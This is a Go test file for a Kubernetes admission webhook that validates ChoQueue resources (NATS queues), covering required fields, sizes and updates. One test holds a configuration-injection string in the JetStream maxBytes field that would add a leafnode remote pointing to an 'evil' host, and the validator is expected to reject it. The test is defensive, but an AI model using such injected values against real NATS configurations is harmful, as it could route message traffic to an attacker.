/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package v1alpha1

import (
	"fmt"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"

	choristerv1alpha1 "github.com/chorister-dev/chorister/api/v1alpha1"
)

var _ = Describe("ChoQueue Webhook", func() {
	var validator ChoQueueCustomValidator

	BeforeEach(func() {
		validator = ChoQueueCustomValidator{}
	})

	Context("When validating ChoQueue", func() {
		It("Should admit a valid queue with size", func() {
			obj := &choristerv1alpha1.ChoQueue{
				Spec: choristerv1alpha1.ChoQueueSpec{
					Application: "myapp",
					Domain:      "events",
					Type:        "nats",
					Size:        "small",
				},
			}
			warnings, err := validator.ValidateCreate(ctx, obj)
			Expect(err).NotTo(HaveOccurred())
			Expect(warnings).To(BeNil())
		})

		It("Should admit a valid queue with resources", func() {
			obj := &choristerv1alpha1.ChoQueue{
				Spec: choristerv1alpha1.ChoQueueSpec{
					Application: "myapp",
					Domain:      "events",
					Type:        "nats",
					Resources:   &corev1.ResourceRequirements{},
				},
			}
			_, err := validator.ValidateCreate(ctx, obj)
			Expect(err).NotTo(HaveOccurred())
		})

		It("Should deny when application is missing", func() {
			obj := &choristerv1alpha1.ChoQueue{
				Spec: choristerv1alpha1.ChoQueueSpec{
					Domain: "events",
					Size:   "small",
				},
			}
			_, err := validator.ValidateCreate(ctx, obj)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("application"))
		})

		It("Should deny when domain is missing", func() {
			obj := &choristerv1alpha1.ChoQueue{
				Spec: choristerv1alpha1.ChoQueueSpec{
					Application: "myapp",
					Size:        "small",
				},
			}
			_, err := validator.ValidateCreate(ctx, obj)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("domain"))
		})

		It("Should deny when neither size nor resources is set", func() {
			obj := &choristerv1alpha1.ChoQueue{
				Spec: choristerv1alpha1.ChoQueueSpec{
					Application: "myapp",
					Domain:      "events",
				},
			}
			_, err := validator.ValidateCreate(ctx, obj)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("size or resources"))
		})

		It("Should apply same rules on update", func() {
			old := &choristerv1alpha1.ChoQueue{
				Spec: choristerv1alpha1.ChoQueueSpec{
					Application: "myapp",
					Domain:      "events",
					Size:        "small",
				},
			}
			updated := &choristerv1alpha1.ChoQueue{
				Spec: choristerv1alpha1.ChoQueueSpec{
					Domain: "events",
					Size:   "small",
				},
			}
			_, err := validator.ValidateUpdate(ctx, old, updated)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("application"))
		})

		It("Should deny a volume without a size that makes sense", func() {
			check := func(size string) error {
				obj := &choristerv1alpha1.ChoQueue{Spec: choristerv1alpha1.ChoQueueSpec{Application: "shop", Domain: "pay", Size: "small", StorageSize: size}}
				_, err := validator.ValidateCreate(ctx, obj)
				_, onUpdate := validator.ValidateUpdate(ctx, obj, obj)
				Expect(onUpdate == nil).To(Equal(err == nil))
				obj.DeletionTimestamp = &metav1.Time{}
				_, onUpdate = validator.ValidateUpdate(ctx, obj, obj)
				Expect(onUpdate).NotTo(HaveOccurred(), "it couldn't lose its finalizer")
				return err
			}
			for _, size := range []string{"ten", "0", "-1Gi"} {
				Expect(check(size)).To(MatchError(ContainSubstring(fmt.Sprintf("%q", size))))
			}
			for _, size := range []string{"5Gi", ""} {
				Expect(check(size)).To(Succeed())
			}
		})

		It("Should deny a memory limit that would write more into the configuration of NATS", func() {
			obj := &choristerv1alpha1.ChoQueue{Spec: choristerv1alpha1.ChoQueueSpec{Application: "shop", Domain: "pay", Size: "small",
				JetStream: &choristerv1alpha1.JetStreamConfig{MaxBytes: "1Gi\n}\nleafnodes { remotes = [{ url: evil }] }\njetstream {"}}}
			_, err := validator.ValidateCreate(ctx, obj)
			Expect(err).To(MatchError(ContainSubstring("spec.jetStream.maxBytes")))
			obj.Spec.JetStream.MaxBytes = "512Mi"
			_, err = validator.ValidateCreate(ctx, obj)
			Expect(err).NotTo(HaveOccurred())
		})

		It("Should allow delete", func() {
			obj := &choristerv1alpha1.ChoQueue{}
			_, err := validator.ValidateDelete(ctx, obj)
			Expect(err).NotTo(HaveOccurred())
		})
	})
})
